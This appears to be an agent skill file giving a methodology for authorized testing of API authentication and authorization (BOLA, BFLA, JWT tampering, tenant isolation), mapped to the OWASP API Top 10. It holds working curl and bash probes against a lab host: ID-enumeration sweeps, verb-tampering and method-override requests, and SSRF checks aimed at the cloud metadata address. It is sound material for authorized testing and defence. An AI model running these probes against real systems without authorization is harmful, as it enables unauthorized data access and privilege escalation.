---
name: api-authn-authz
description: Test API authentication and authorization for BOLA, BFLA, broken token handling, and role-matrix failures using controlled accounts in authorized assessments.
---
# API Authentication & Authorization

Prove who the API believes you are, what it lets you do, and where that enforcement breaks — with controlled accounts only.

## Overview
**Level:** <kbd>Operator</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>

Authentication answers who is calling. Authorization answers what that
caller may see or do. APIs fail at both, and the failures differ.

Authentication failures include weak token validation, leaked or
long-lived credentials, broken session handling, and login flows that
can be confused or bypassed. Authorization failures include accessing
another user's objects (BOLA), invoking functions reserved for higher
roles (BFLA), and crossing tenant boundaries.

> **The principle:** Every claim is proven by replaying the same request with different identities and comparing the results.

This skill provides a PoC-level, authorized-testing methodology built around controlled test accounts, explicit role matrices, and pairwise comparison.

Core principles:

- Test with accounts you own or were supplied; never real user data.
- Compare identities pairwise: anonymous, owner, peer, higher role.
- One variable per replay: identity, object, function, or tenant.
- A 200 alone proves nothing; the response body decides.
- Record the expected result before testing, from the role matrix.
- Non-destructive proofs: read first; write proofs use test objects.
- Enforcement must be server-side; client hiding is not a control.

Key terms used throughout:

| Term | Meaning |
|---|---|
| BOLA | Broken object level authorization: another user's object by ID |
| BFLA | Broken function level authorization: a function above your role |
| IDOR | Older name for object reference flaws, same family as BOLA |
| Horizontal escalation | Same role, another user's data or actions |
| Vertical escalation | Lower role gaining higher-role capability |
| Tenant crossing | Data or actions leaking across organizations |
| Role matrix | Expected allow/deny grid: roles x functions x objects |

## When to use

Use this skill when:

- An API assessment includes authenticated endpoints of any kind.
- Multiple roles exist: user, manager, admin, support, service.
- Object IDs appear in paths, queries, headers, or request bodies.
- The application is multi-tenant or has organizations and teams.
- Tokens, API keys, sessions, or OAuth flows carry identity.
- A previous scan reported possible IDOR or privilege issues.
- New roles, plans, or permission features were recently shipped.
- GraphQL fields or mutations vary by caller role.
- Mobile and web clients call the same API with different entitlements.

Do not use this skill as the primary method when:

- The API is fully public with no identity concept at all.
- No test accounts can be supplied and account creation is out of scope.
- The task is credential stuffing or password spraying at scale.
- The task is purely discovery, with no authenticated surface yet.

## Authorization & scope

> [!CAUTION]
> **Authorization gate.** Record target, scope, and permission BEFORE any active step. Authorized use only. No exceptions, no implied permission.

Before testing any identity behaviour, write down:

- Client or program name and the authorizing document or ticket.
- In-scope hosts, base paths, versions, and tenants.
- Every test account supplied: role, tenant, and owned object IDs.
- Whether account self-registration is permitted for extra roles.
- Whether role-change, invite, and admin functions may be exercised.
- Data rules: test objects only, masking, retention, and deletion.
- Rate limits, lockout risk, and testing windows.
- Whether login, MFA, password reset, and token flows are in scope.
- Stop procedure and emergency contact if accounts lock or data leaks.
- Explicit exclusions: real users, production admins, billing actions.

Authorization rules:

1. Never test authorization against a real user's objects.
2. Create or use paired test accounts so owner and peer are both yours.
3. If a proof would touch real data, stop and report the design flaw
   from the test-account evidence you already have.
4. Brute force, credential stuffing, and password spraying are
   separate techniques; they need separate, explicit permission.
5. Lockout testing can deny service to others; confirm it is allowed.
6. A token found in a client or public code is reported, not abused.
7. Admin functions that create, invite, or delete users are exercised
   only on test tenants and test accounts.
8. If a test unexpectedly returns real data, stop, mask it, report it.
9. Log every account, role change, and token used during the test.
10. Delete or hand back all test artifacts as the engagement requires.

Account plan template:

| Account | Role | Tenant | Owns objects | Purpose |
|---|---|---|---|---|
| A | Standard user | Tenant 1 | Test objects A1, A2 | Owner baseline |
| B | Standard user | Tenant 1 | Test objects B1, B2 | Peer / horizontal peer |
| C | Standard user | Tenant 2 | Test objects C1 | Tenant-crossing peer |
| D | Manager or admin | Tenant 1 | None needed | Vertical baseline |
| None | Anonymous | None | None | Unauthenticated baseline |

## Workflow

```mermaid
flowchart TD
    A["1 · Scope and account setup"] --> B["2 · Authentication baseline"] --> C["3 · Role matrix construction"] --> D["4 · Unauthenticated testing"] --> E["5 · Horizontal (BOLA) testing"] --> F["6 · Vertical (BFLA) testing"] --> G["7 · Tenant isolation testing"] --> H["8 · Token and session handling"] --> I["9 · Confirmation and cleanup"]
```

### Phase 1 — Scope and account setup

1. Complete the scope record and account plan above.
2. Verify each test account logs in and note its identity claims.
3. Create paired test objects under accounts A and B.
4. Record each object's ID, type, owner, and tenant.

### Phase 2 — Authentication baseline

5. Capture a clean login and token issuance for each account.
6. Record token type, lifetime, claims, and storage location.
7. Confirm which endpoints accept which credential types.
8. Note session behaviour after logout and after password change.

### Phase 3 — Role matrix construction

9. List every function: read, create, update, delete, export, admin.
10. List every object type and its identifier locations.
11. Fill the expected matrix from documentation and UI behaviour.
12. Mark cells unknown where expectation cannot be sourced.

### Phase 4 — Unauthenticated testing

13. Replay representative requests with no credentials at all.
14. Replay with malformed, empty, and expired credentials.
15. Record which endpoints answer and with what data.
16. Compare against the matrix expectation for anonymous callers.

### Phase 5 — Horizontal (BOLA) testing

17. As account B, request account A's test objects by ID.
18. Cover path, query, header, and body ID locations.
19. Cover read first, then write using only test objects.
20. Record status, body difference, and whether data returned.

### Phase 6 — Vertical (BFLA) testing

21. As a standard user, call manager and admin functions.
22. Use function paths learned from docs, clients, and D's traffic.
23. Test role fields on registration and profile update requests.
24. Record any function that executes instead of denying.

### Phase 7 — Tenant isolation testing

25. As account C, request Tenant 1 test objects and functions.
26. Swap tenant identifiers in paths, headers, and claims where present.
27. Check list and search endpoints for cross-tenant leakage.
28. Verify exports and reports respect the same boundary.

### Phase 8 — Token and session handling

29. Test token expiry, revocation, and reuse after logout.
30. Test token tampering at PoC level: signature, claims, algorithm.
31. Test API key scope, rotation, and per-key restrictions.
32. Test OAuth scope and audience handling where flows are in scope.

### Phase 9 — Confirmation and cleanup

33. Re-run every positive finding once with fresh captures.
34. Confirm the finding is not a test-account configuration error.
35. Remove test objects or hand them to the client as agreed.
36. Write findings as Evidence -> Finding -> Path.

## Techniques

### Authentication baseline checks

| Check | Variant | Weak signal | Strong control |
|---|---|---|---|
| No credentials | Header omitted entirely | Data returned | 401 with clear scheme |
| Empty credentials | Blank token or cookie | Request accepted | 401, no fallback identity |
| Malformed token | Truncated or random value | Different error, still served | Uniform 401 |
| Expired token | Past expiry, otherwise valid | Accepted | 401, re-auth required |
| Wrong credential type | API key where session expected | Accepted silently | Rejected per endpoint policy |
| Mixed credentials | Token of A, cookie of B | Identity confusion | One identity wins, logged |
| Scheme confusion | Basic vs Bearer swap | Fallback accepted | Only declared schemes work |
| Header placement | Token in query instead of header | Accepted in URL | Header-only enforcement |

### Token handling: JWT and bearer tokens

| Test | Method at PoC level | Vulnerable signal |
|---|---|---|
| Signature verification | Alter one character of the signature | Token still accepted |
| Claim tampering | Change user ID or role claim, re-encode unsigned copy | API trusts edited claims |
| Algorithm confusion | Present token declaring a weaker algorithm | Accepted without proper key checks |
| None-algorithm handling | Present an unsigned-form token | Accepted as authenticated |
| Key identifier (kid) | Note whether kid is honoured from the token | Server follows attacker-chosen key source |
| Expiry (exp) | Replay after expiry | Accepted beyond stated lifetime |
| Not-before / issued-at | Replay with inconsistent times | Time claims ignored |
| Audience (aud) | Present token issued for another service | Accepted by this API |
| Issuer (iss) | Present token from a test tenant issuer | Cross-issuer trust |
| Scope claim | Use a read-scoped token on a write endpoint | Scope not enforced |

### API keys, sessions, and OAuth

| Mechanism | Test focus | Common failure |
|---|---|---|
| API keys | Scope, per-key restrictions, rotation | One key, full account power, forever |
| Key in URL | Whether query-string keys are accepted | Keys leak via logs and referers |
| Session cookies | Flags, expiry, rotation on login | Session survives logout or reset |
| Refresh tokens | Reuse, rotation, revocation | Old refresh token keeps working |
| OAuth authorization code | Redirect and state validation | Code accepted at wrong client |
| OAuth scopes | Granted vs enforced scopes | Token exceeds what user approved |
| Client credentials | Service-to-service audience | Service token accepted as a user |
| Personal access tokens | Scope selection at creation | Default scope is full access |

### BOLA: broken object level authorization

Object ID locations to test — all of them, per endpoint family:

| Location | Example shape | Notes |
|---|---|---|
| Path segment | Object ID in the resource path | Most common, test first |
| Query parameter | ID passed as a filter or selector | Often missed by route checks |
| Request body | ID inside JSON create/update | Nested IDs are high value |
| Header | Tenant or account header | Header identity may be trusted |
| Nested parent | Child ID under another user's parent | Parent checked, child not |
| GraphQL argument | ID as field argument | Resolver-level checks vary |
| Batch body | Array of IDs in one request | One unauthorized ID in many |
| Export selector | IDs choosing export contents | Exports bypass per-object checks |

BOLA test procedure per endpoint:

1. Capture the owner's successful request and response.
2. Replay as the peer account, changing only the credential.
3. Replay as anonymous, changing only the credential.
4. Compare status, body fields, and record counts.
5. For writes, target only peer-owned test objects, then verify
   state as the owner to confirm whether the write landed.
6. Repeat for list, detail, update, delete, and export variants.

Interpreting results:

| Result as peer | Interpretation |
|---|---|
| 200 with owner's data | Confirmed BOLA |
| 200 with peer's own data only | ID ignored or re-scoped; note it |
| 403 | Object-level check present for this variant |
| 404 | Hiding pattern; consistent 404 is a valid control |
| 400 | Validation rejected it; inspect the error for ID hints |
| Different fields than owner sees | Partial leakage; field-level flaw |

### BFLA: broken function level authorization

| Function family | Typical restriction | Test as |
|---|---|---|
| User administration | Admin only | Standard user |
| Role assignment | Admin only | Standard user, manager |
| Invitations and onboarding | Manager and above | Standard user |
| Billing and plan changes | Owner or billing role | Member, standard user |
| Exports and reports | Manager and above | Standard user |
| Audit log access | Admin or security role | Any lower role |
| Support impersonation | Support role only | Standard user |
| Feature-flag and config writes | Admin only | Any lower role |
| Delete and purge operations | Owner or admin | Member, peer user |

BFLA test procedure:

1. Learn the function surface from the higher role's own traffic.
2. Replay each function as each lower role, unchanged otherwise.
3. Use test tenants and test targets for any state-changing call.
4. Record whether the function executed, denied, or hid.
5. Check indirect routes: bulk, batch, and async job variants.
6. Check the same function on older API versions in scope.

Function-level edge cases:

- Method matters: GET denied but POST allowed on the same function.
- Content type matters: form variant skips a check the JSON path has.
- Async jobs: the job-creation check exists, the job-result read does not.
- Scheduled and webhook-triggered variants may skip interactive checks.
- GraphQL mutations often miss checks that REST equivalents enforce.

### Role matrices

Build the matrix before testing; test against it, not from memory.

| Role \ Function | Read own | Read peer | Export | Manage users | Billing |
|---|---|---|---|---|---|
| Anonymous | Deny | Deny | Deny | Deny | Deny |
| Standard user | Allow | Deny | Deny | Deny | Deny |
| Manager | Allow | Team only | Allow | Team only | Deny |
| Admin | Allow | Allow | Allow | Allow | Allow |
| Billing owner | Allow | Deny | Allow | Deny | Allow |

Matrix discipline:

- One row per real role, including service and support roles.
- One column per function family, including export and delete.
- Fill expected values from docs, UI, or client statement of intent.
- Mark unknown cells; unknown expectations are a finding risk area.
- Every tested cell gets a result: pass, fail, or not tested.
- Report the completed matrix as an appendix to the findings.

### Privilege escalation paths

| Path | Mechanism | PoC-level check |
|---|---|---|
| Role field on update | Client sends role in profile body | Submit test role change for own test account |
| Role field on registration | Sign-up body accepts a role value | Register a test account requesting a higher role |
| Group/team join | Joining a group grants its powers | Join test group as low role, re-test functions |
| Invitation acceptance | Invite token carries elevated role | Accept a test invite, verify granted role |
| Mass assignment | Extra body fields bind to the model | Add one permission-like field to a test update |
| Claim injection | Identity claims taken from client input | Note fields the server echoes into tokens |
| Plan or tier flag | Paid tier flag settable via update | Flip test account tier field, re-check access |

Rules: escalate only test accounts, only inside test tenants, and
record the before/after role from an authoritative read (profile or
admin view) — never from the submitted value alone.

### Tenant isolation

| Surface | Crossing test | Leakage signal |
|---|---|---|
| Detail reads | Tenant 2 account reads Tenant 1 object | Object data returned |
| Lists and search | Query without tenant filter as Tenant 2 | Foreign records appear |
| Tenant header swap | Change tenant header, keep own token | Server trusts the header |
| Tenant claim mismatch | Token tenant vs path tenant differ | Path wins silently |
| Shared search index | Global search as Tenant 2 | Cross-tenant titles or snippets |
| Files and attachments | Foreign file ID requested directly | File served without tenant check |
| Invitations | Invite code from Tenant 1 used in Tenant 2 | Membership granted cross-tenant |

A tenant boundary that holds on reads but fails on search, export, or
files is still a confirmed crossing; report the exact surface.

### GraphQL authorization

| Check | Variant | Signal |
|---|---|---|
| Field-level auth | Sensitive field queried as low role | Field resolves instead of erroring |
| Mutation auth | Admin mutation as standard user | Mutation executes |
| Node / global ID | Relay-style ID of a foreign object | Object returned by global lookup |
| Nested traversal | Reach foreign object via a public parent | Deep resolver skips the check |
| Batch queries | Authorized and unauthorized in one batch | Unauthorized part still resolves |
| Introspection per role | Compare schema visibility per role | Hidden types revealed to low roles |

GraphQL proofs need the exact query document saved with the identity
used; a screenshot of a data response without the query is not evidence.

## Tooling

### Terminal

- `curl` — replay requests with swapped credentials and headers.
- `jq` — diff JSON responses between identities field by field.
- A scripting runtime — run matrix sweeps over test accounts only.
- JWT decoders — inspect claims of your own test tokens offline.
- Base64 tools — prepare single-claim tamper variants of test tokens.

> [!TIP]
> Terminal discipline: script the pairwise replays so owner, peer, and anonymous runs differ only in the credential, and log every request count. Never point an automated sweep at real user IDs.

### Browser

- Separate browser profiles per test account to prevent mix-ups.
- Developer tools — capture the higher role's real function traffic.
- Storage inspection — see how tokens and sessions are stored client-side.
- Incognito comparison — clean anonymous baseline for any endpoint.

### Burp Suite via Burp MCP

- Proxy history — source of owner and higher-role baseline requests.
- Repeater — manual pairwise replays with one identity change at a time.
- Comparer — diff owner vs peer responses to spot leaked fields.
- Intruder — small, authorized ID sweeps over test-object ranges only.
- Autorize-style workflows — systematic per-role replay where available.
- Decoder — inspect and rebuild test token variants for replay.
- Session handling notes — track which credential each tab is using.

> [!WARNING]
> Never invent local paths for tools or extensions. Refer to tools by name and role; obtain them only through approved, documented channels for the engagement.

## Deep dive: OWASP API Security Top 10 (2023) mapped methodology

The OWASP API Security Top 10 (2023) is the taxonomy most clients
already use in their own risk registers. Mapping every test in this
skill to API1 through API10 makes coverage auditable: a reviewer can
see which category each replay belongs to and which categories were
not in scope. The table below is the map; the subsections that follow
give the per-item test cases you actually run with paired accounts.

| OWASP ID | Category | Primary sections in this skill |
|---|---|---|
| API1:2023 | Broken Object Level Authorization | BOLA enumeration, tenant isolation |
| API2:2023 | Broken Authentication | Token handling, session handling, API keys |
| API3:2023 | Broken Object Property Level Authorization | Mass assignment, excessive data exposure |
| API4:2023 | Unrestricted Resource Consumption | Rate limiting and resource consumption |
| API5:2023 | Broken Function Level Authorization | BFLA, verb tampering, version drift |
| API6:2023 | Unrestricted Access to Sensitive Business Flows | Business-flow abuse, batch and export abuse |
| API7:2023 | Server Side Request Forgery | SSRF-adjacent authorization checks |
| API8:2023 | Security Misconfiguration | Gateway misconfiguration, CORS, headers |
| API9:2023 | Improper Inventory Management | Version drift, shadow and zombie APIs |
| API10:2023 | Unsafe Consumption of APIs | Upstream API trust, federation, webhooks |

### API1:2023 — Broken Object Level Authorization

Test cases, run for every object type in the inventory:

1. Owner reads own object; peer reads the same ID; anonymous reads it.
2. Peer updates and deletes the peer-owned copy first, then attempts
   the same verbs on the owner's ID using only test objects.
3. ID supplied in path, query, JSON body, form body, and header.
4. ID supplied nested: foreign parent with own child, own parent with
   foreign child, both foreign.
5. List endpoint filtered by foreign owner ID, tenant ID, and no filter.
6. Search endpoint queried with a term that only matches the owner's
   test object title.
7. Export endpoint requested with a foreign ID in the selector body.
8. Batch endpoint with nine own IDs and one foreign ID in the middle
   of the array; check whether the whole batch fails or the foreign
   item silently succeeds.

Pass condition: peer and anonymous receive 403 or a consistent 404
for every variant, and list, search, and export never contain the
foreign test object. Any 200 carrying the foreign object's fields is
a confirmed API1 finding, regardless of status-code arguments.

### API2:2023 — Broken Authentication

Test cases:

1. Expired access token replayed on read and write endpoints.
2. Access token replayed after logout, after password change, and
   after an administrator revokes the session in the admin console.
3. Refresh token replayed twice in sequence; replayed after rotation;
   replayed from a second client with a different User-Agent.
4. Password-reset token replayed after a second reset was requested.
5. Login response compared for existing and non-existing accounts:
   status, body, and timing must not reveal which case occurred.
6. MFA step skipped by calling the post-MFA endpoint directly with
   only the first-factor token.
7. Credential type confusion: API key presented where a session is
   required, session presented where a service token is required.
8. Token issued for tenant 1 presented to tenant 2 hostnames and to
   the shared hostname with a tenant 2 path prefix.

Pass condition: every replay outside its intended lifetime, scope,
or step returns 401, and the error shape is uniform.

### API3:2023 — Broken Object Property Level Authorization

This category splits into excessive data exposure and mass
assignment; both are covered in depth in their own deep dive below.

Test cases:

1. Read responses diffed field by field against the fields the
   official client actually renders; every extra field is listed.
2. Update request replayed with one extra property per attempt:
   role, isAdmin, tenantId, ownerId, balance, verified, plan.
3. Create request replayed with server-owned properties pre-set:
   createdAt in the past, status already approved, internal note.
4. Nested object update: extra property placed one level deep inside
   an address, profile, or settings sub-object.

Pass condition: extra response fields contain no sensitive data the
caller has no business need for, and extra request properties are
ignored or rejected, never persisted.

### API4:2023 — Unrestricted Resource Consumption

Test cases:

1. Page size pushed from the default to 10, 100, 1000, and 100000
   on every list endpoint; record response size and latency.
2. GraphQL query depth and alias count increased in steps.
3. File upload at, just below, and just above the documented limit.
4. Expensive filter combinations: unindexed search terms, wide date
   ranges, and regex-shaped inputs where the API accepts them.
5. Concurrent export jobs started as one low-role account.

Pass condition: server-side caps exist independent of the client,
oversized requests are rejected cheaply, and cost is attributed per
identity so one account cannot exhaust the shared budget.

### API5:2023 — Broken Function Level Authorization

Test cases:

1. Every admin and manager function captured from the higher role's
   traffic replayed as a standard user and as anonymous.
2. Same function replayed with GET, POST, PUT, PATCH, and DELETE.
3. Same function replayed on the current version and on every older
   version still answering.
4. Function reached directly, through a batch wrapper, and through
   an asynchronous job endpoint; the job result read is tested too.
5. Function replayed with the role claim removed from the token by
   using a token from a role that never had the function.

Pass condition: the function denies every caller below its role on
every verb, version, and indirect route.

### API6:2023 — Unrestricted Access to Sensitive Business Flows

Business flows are the endpoints an attacker automates for value:
account creation, coupon redemption, password reset, invite sending,
checkout, and content posting.

Test cases:

1. Coupon or voucher code redeemed twice, in parallel, and after the
   campaign end date carried in the response.
2. Invite endpoint called in a loop for test addresses; check for
   per-account and per-target throttling.
3. Password-reset requests for a test account from many source
   identities; check whether the account is spammed or locked.
4. Checkout or booking flow replayed skipping the payment-confirmation
   step by calling the fulfilment endpoint directly.
5. Account-creation flow checked for role, plan, and tenant fields
   the registration form never shows.

Pass condition: each flow enforces its business invariant server-side
(single use, step order, quota) rather than relying on the client to
behave.

### API7:2023 — Server Side Request Forgery

Kept brief here; the dedicated SSRF skill owns the full method.

Test cases at authorization depth only:

1. URL-accepting parameters (webhook URL, avatar import, document
   fetch) pointed at https://api.lab.local/internal/health from a
   low-role account that should never reach internal services.
2. The same parameter pointed at the cloud metadata address
   169.254.169.254 in a lab deployment where that is in scope.
3. Redirect handling: a lab URL that redirects to an internal path,
   checking whether the fetcher follows it without re-validation.

Pass condition: outbound fetches are allow-listed by destination,
internal ranges are refused, and the feature is role-gated where the
business does not need it for every user.

### API8:2023 — Security Misconfiguration

Test cases:

1. CORS preflight from an unrelated origin with credentials; check
   whether Access-Control-Allow-Origin reflects the origin together
   with Access-Control-Allow-Credentials: true.
2. Verbose error responses on malformed tokens and missing objects;
   stack traces, framework names, and SQL fragments are findings.
3. Debug, actuator, metrics, and documentation endpoints requested
   as anonymous and as a standard user.
4. TLS and cookie flags observed on the session cookie: Secure,
   HttpOnly, SameSite, and a scoped Path.
5. Default or example credentials from the product documentation
   tried only where the scope record explicitly allows it.

Pass condition: no debug surface answers below admin, CORS never
combines reflection with credentials, and errors reveal no internals.

### API9:2023 — Improper Inventory Management

Test cases:

1. Version inventory built from documentation, client bundles,
   mobile apps, and route brute force, then compared with the
   client's stated inventory; every extra version is tested.
2. The full BOLA and BFLA matrix re-run against the oldest version
   still answering.
3. Beta, staging, and internal hostnames found in scope checked for
   weaker authentication than production.
4. Deprecated endpoints that the current client no longer calls
   replayed with current tokens.

Pass condition: every answering version enforces the same matrix;
an unmaintained version that answers at all is an inventory finding.

### API10:2023 — Unsafe Consumption of APIs

Test cases:

1. Webhook receiver behaviour: does the API verify the provider's
   signature before trusting a status change in the payload?
2. Upstream data rendering: a partner-supplied display name carrying
   markup replayed through the consuming API to a second client.
3. Redirect trust: an upstream 302 followed to an unrelated host
   during an import or synchronization flow.
4. Schema trust: an upstream response with an unexpected type (string
   where an integer is expected) sent through the integration.

Pass condition: consumed data is validated like untrusted user
input, webhook signatures are verified, and redirects are bounded.

Detection and defence for the OWASP mapping: log denials per
category so a spike in API1 or API5 denials is alertable; track the
matrix in version control and fail the build when a new endpoint has
no matrix row; review the API9 inventory monthly against DNS and
gateway route tables.

## Deep dive: BOLA and IDOR systematic enumeration

Casual ID swapping finds the easy cases. Systematic enumeration
finds the pattern: which ID spaces are predictable, which endpoints
share a check and which do not, and where nested or batch routes
skip the check that the simple detail route enforces.

### Object ID patterns and predictability

Classify every ID you observe before testing it:

| Pattern | Example shape in lab traffic | Predictability | Test focus |
|---|---|---|---|
| Sequential integer | 1001, 1002, 1003 | Fully enumerable | Neighbour IDs, gaps, deleted IDs |
| Timestamp-derived | 202612091001 | Guessable window | IDs around a known creation time |
| Short random | 8 hex characters | Brute-forceable space | Rate limits on 404 responses |
| UUID v4 | Random 122-bit value | Not guessable | Leakage of the value itself |
| UUID v1 | Time and node embedded | Timestamp predictable | Decode time, predict neighbours |
| Encoded integer | Base64 of the raw integer | Reversible | Decode, increment, re-encode |
| Composite | Tenant prefix plus sequence | Partially predictable | Swap prefix, keep sequence |
| Slug | Human-readable name | Often enumerable | Dictionary of likely names |

Decode before you guess. A Relay-style global ID is usually Base64
and decodes to a type name plus the raw internal ID:

```bash
echo "T3JkZXI6MTAwMQ==" | base64 -d
# Output: Order:1001
printf 'Order:1002' | base64
# Output: T3JkZXI6MTAwMg==
```

UUID version check on IDs harvested from your own test objects:

```bash
curl -s https://api.lab.local/api/v1/orders \
  -H "Authorization: Bearer lab-token-user-a-9f3c" | \
  jq -r '.[].id' | \
  awk '{ v = substr($0, 15, 1); print $0, "version=" v }'
```

Version 1 values deserve a predictability note in the report even
when the authorization check itself holds, because the ID space is
time-ordered and leaks creation times.

### Enumeration workflow with paired accounts

The sweep below walks a small lab ID range as the peer account and
records only the IDs that return the owner's marker string. It is
deliberately small and slow; authorization to sweep wider ranges
belongs in the scope record, not in the script.

```bash
#!/usr/bin/env bash
# bola-sweep.sh - peer replay over a lab test ID range
# Owner objects: 1001-1010 created by account A. Peer: account B.
set -u
BASE="https://api.lab.local"
PEER_TOKEN="lab-token-user-b-41ad"
OWNER_MARKER="lab-order-alpha"

for id in $(seq 1001 1010); do
  body=$(curl -s "https://api.lab.local/api/v1/orders/${id}" \
    -H "Authorization: Bearer ${PEER_TOKEN}")
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://api.lab.local/api/v1/orders/${id}" \
    -H "Authorization: Bearer ${PEER_TOKEN}")
  if printf '%s' "$body" | grep -q "$OWNER_MARKER"; then
    printf 'HIT  id=%s status=%s marker found\n' "$id" "$code"
  else
    printf 'ok   id=%s status=%s\n' "$id" "$code"
  fi
  sleep 0.3
done
```

Run it once as the owner as a control: every ID should hit. Run it
as anonymous with the header removed: no ID should hit. The peer run
is the finding; the two controls prove the sweep itself is sound.

Field-level diffing catches partial leakage that a marker search
misses. Capture both identities and diff with jq:

```bash
curl -s https://api.lab.local/api/v1/orders/1001 \
  -H "Authorization: Bearer lab-token-user-a-9f3c" | \
  jq -S . > /tmp/owner-1001.json

curl -s https://api.lab.local/api/v1/orders/1001 \
  -H "Authorization: Bearer lab-token-user-b-41ad" | \
  jq -S . > /tmp/peer-1001.json

diff -u /tmp/owner-1001.json /tmp/peer-1001.json
```

An empty peer body with status 200 is not a pass until the diff
proves it; some APIs return the object shell with fields nulled,
which still leaks existence, timestamps, and relationships.

### ID locations beyond the path

Run the same peer replay with the ID in each carrier:

```bash
# Query parameter carrier
curl -s "https://api.lab.local/api/v1/invoices?invoice_id=1001" \
  -H "Authorization: Bearer lab-token-user-b-41ad"

# JSON body carrier on a lookup endpoint
curl -s -X POST https://api.lab.local/api/v1/invoices/lookup \
  -H "Authorization: Bearer lab-token-user-b-41ad" \
  -H "Content-Type: application/json" \
  -d '{"invoice_id": 1001}'

# Header carrier used by some internal-style APIs
curl -s https://api.lab.local/api/v1/invoices/current \
  -H "Authorization: Bearer lab-token-user-b-41ad" \
  -H "X-Invoice-Id: 1001"

# Form body carrier on the legacy variant
curl -s -X POST https://api.lab.local/api/v1/legacy/invoice \
  -H "Authorization: Bearer lab-token-user-b-41ad" \
  -d "invoice_id=1001"
```

A check implemented in route middleware often covers the path
carrier only. Body and header carriers reach the handler through a
different code path and are the most common place for the check to
be absent.

### Nested objects and parent-child confusion

Nested routes create four combinations; test all four:

| Parent | Child | Expected for peer |
|---|---|---|
| Own | Own | Allow |
| Own | Foreign | Deny |
| Foreign | Own | Deny or re-scope to own parent |
| Foreign | Foreign | Deny |

```bash
# Peer parent 2007, owner child order 1001 nested under it
curl -s https://api.lab.local/api/v1/accounts/2007/orders/1001 \
  -H "Authorization: Bearer lab-token-user-b-41ad"

# Owner parent 1007, peer asks for own child 2001 under it
curl -s https://api.lab.local/api/v1/accounts/1007/orders/2001 \
  -H "Authorization: Bearer lab-token-user-b-41ad"

# Child fetched directly without the parent, as a control
curl -s https://api.lab.local/api/v1/orders/1001 \
  -H "Authorization: Bearer lab-token-user-b-41ad"
```

The classic flaw: the handler authorizes the parent in the path and
then loads the child by its own ID alone. If the direct child route
denies but the nested route allows, the check lives on the wrong
layer and the report should say exactly that.

### Batch, bulk, and list endpoints

Batch endpoints fail differently: authorization is often checked on
the request as a whole, not per item.

```bash
# Nine peer IDs and one owner ID in a single batch read
curl -s -X POST https://api.lab.local/api/v1/orders/batch-get \
  -H "Authorization: Bearer lab-token-user-b-41ad" \
  -H "Content-Type: application/json" \
  -d '{"ids": [2001, 2002, 2003, 2004, 2005, 2006, 2007, 2008, 2009, 1001]}' | \
  jq '.results[] | {id, title, owner_id}'
```

Variants to run on every batch surface:

1. Foreign ID first, last, and in the middle of the array.
2. Duplicate foreign ID repeated ten times; check error handling.
3. Batch write (bulk update) with a foreign ID among own IDs; verify
   state as the owner afterwards, not from the batch response alone.
4. Batch delete requested for a foreign test ID; verify existence
   as the owner afterwards.
5. List endpoint with an owner filter parameter set to the foreign
   owner's account ID.
6. Pagination walk: page through a shared list as the peer and
   collect every owner ID that appears across all pages.

Detection and defence: authorize per item inside batch handlers and
return per-item results; log batch requests whose item ownership is
mixed; alert on enumeration-shaped traffic (sequential IDs, high
404 ratio) per identity; prefer unguessable IDs as depth, never as
the control itself.

## Deep dive: Broken function level authorization

BFLA is proven with the higher role's own requests. Guessing admin
paths is the fallback, not the method: capture what the admin client
actually sends, then replay it byte-for-byte as lower roles.

### Admin endpoint discovery

Sources, in reliability order:

1. Traffic of the supplied admin account in the proxy history.
2. Published API documentation and OpenAPI documents in scope.
3. JavaScript bundles and mobile apps calling the same API.
4. Route wordlists with kiterunner against the lab host (see the
   tooling deep dive for the full workflow).
5. Error and OPTIONS responses that enumerate allowed methods.

OpenAPI documents are frequently public when the API is not:

```bash
for path in openapi.json swagger.json api-docs .well-known/openapi.json; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://api.lab.local/${path}")
  printf '%s %s\n' "$code" "$path"
done
```

A 200 here is not automatically a finding; a 200 that documents
admin functions the client never intended to publish feeds the
BFLA test list and belongs in the inventory notes.

### Verb tampering

Authorization middleware is often bound to a method and route pair.
Replaying the same function with every verb exposes partial rules:

```bash
for method in GET POST PUT PATCH DELETE; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X "$method" \
    https://api.lab.local/api/v1/admin/users/2001/role \
    -H "Authorization: Bearer lab-token-user-b-41ad" \
    -H "Content-Type: application/json" \
    -d '{"role": "member"}')
  printf '%s %s\n' "$method" "$code"
done
```

Also test method-override carriers that frameworks honour:

```bash
# Override header honoured by several frameworks and proxies
curl -s -X POST https://api.lab.local/api/v1/admin/users/2001/role \
  -H "Authorization: Bearer lab-token-user-b-41ad" \
  -H "X-HTTP-Method-Override: DELETE" \
  -H "Content-Type: application/json" \
  -d '{}'

# Override field in a form body
curl -s -X POST https://api.lab.local/api/v1/admin/users/2001 \
  -H "Authorization: Bearer lab-token-user-b-41ad" \
  -d "_method=DELETE"
```

Interpretation: a deny on the documented verb and an execute on any
other verb or override carrier is a confirmed BFLA variant. Record
the state change as the admin account afterwards; a 200 with an
error body is not an execution.

### Version drift: v1 versus v2

Older versions keep old checks. Build the function list once, then
replay it across every version prefix that answers:

```bash
for version in v1 v2 v3; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://api.lab.local/api/${version}/admin/users" \
    -H "Authorization: Bearer lab-token-user-b-41ad")
  printf '%s admin/users as standard user: %s\n' "$version" "$code"
done
```

Drift patterns to name in the report:

- v2 enforces the role check, v1 authenticates only.
- v1 accepts a role field on update that v2 rejects (mass assignment
  that was fixed forward but never back-ported).
- v1 returns full objects where v2 applies field filtering, so the
  excessive-data-exposure fix is bypassed by changing the prefix.
- The mobile-pinned version cannot be retired by the client, which
  is why the fix must be back-ported rather than the version closed.

### Indirect and asynchronous function routes

1. Job creation as a low role for a report that the low role cannot
   read directly; then read the job result by its ID (a BOLA check
   on the job object decides the outcome).
2. Webhook replay and scheduled-job configuration endpoints, which
   often sit outside the interactive authorization middleware.
3. Import endpoints that accept a file of operations: one admin
   operation row inside an otherwise ordinary import file.
4. Support and impersonation helpers: replay the impersonation start
   call as a standard user, and check whether an impersonation token
   is issued even when the UI never shows the feature.

Detection and defence: define authorization per function in one
policy layer keyed by function identity, not by route and method
pairs; deny unknown verbs on known functions; apply the same policy
to every version or retire the version at the gateway; log function
denials by caller role so a low role probing admin functions is
visible.

## Deep dive: Mass assignment and excessive data exposure

API3:2023 joins two directions of the same flaw: the API returns
more properties than the caller should see, and it accepts more
properties than the caller should set.

### Excessive data exposure testing

